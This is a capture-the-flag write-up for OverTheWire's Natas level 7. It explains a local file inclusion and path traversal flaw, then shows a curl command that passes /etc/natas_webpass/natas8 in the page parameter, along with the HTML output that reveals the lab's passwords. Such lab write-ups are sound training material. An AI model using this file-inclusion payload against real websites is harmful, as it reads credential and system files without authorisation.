# How to solve
Looks like the `index.php?page=...` defines what page will be shown, so with the hint that the password for natas8 is in the `/etc/natas_webpass/natas8` file, we insert this path in the page parameter and the password is shown.
Searching a little more this vulnerability can be classified as:
- *Local File Inclusion (LFI)*
Occurs when an web app loads a local file of the server from an user input and it can lead to a *Remote Code Execution(RCE)*
- *Path Transversal (Directory Transversal)* 
Occurs when the attacker navigates between the folders by adding `../` to the path in the URL and gains access to sensitive data that should not be accessible
# Commands used
so to get the content of the `/etc/natas_webpass/natas8` we ran:

``` shell
./scripts/curl_script.sh 7 B1szg95UcTnrzwnF3i3TzYHlyYh8iBV0 "" index.php?page=/etc/natas_webpass/natas8
```

and the output was:

``` html
<html>
<head>
<!-- This stuff in the header has nothing to do with the level -->
<link rel="stylesheet" type="text/css" href="http://natas.labs.overthewire.org/css/level.css">
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/jquery-ui.css" />
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/wechall.css" />
<script src="http://natas.labs.overthewire.org/js/jquery-1.9.1.js"></script>
<script src="http://natas.labs.overthewire.org/js/jquery-ui.js"></script>
<script src=http://natas.labs.overthewire.org/js/wechall-data.js></script><script src="http://natas.labs.overthewire.org/js/wechall.js"></script>
<script>var wechallinfo = { "level": "natas7", "pass": "B1szg95UcTnrzwnF3i3TzYHlyYh8iBV0" };</script></head>
<body>
<h1>natas7</h1>
<div id="content">

<a href="index.php?page=home">Home</a>
<a href="index.php?page=about">About</a>
<br>
<br>
ugXL95KQmUAJJj6bMezOlBNDyI9Imwkc

<!-- hint: password for webuser natas8 is in /etc/natas_webpass/natas8 -->
</div>
</body>
</html>
```
# Password for the next level
ugXL95KQmUAJJj6bMezOlBNDyI9Imwkc
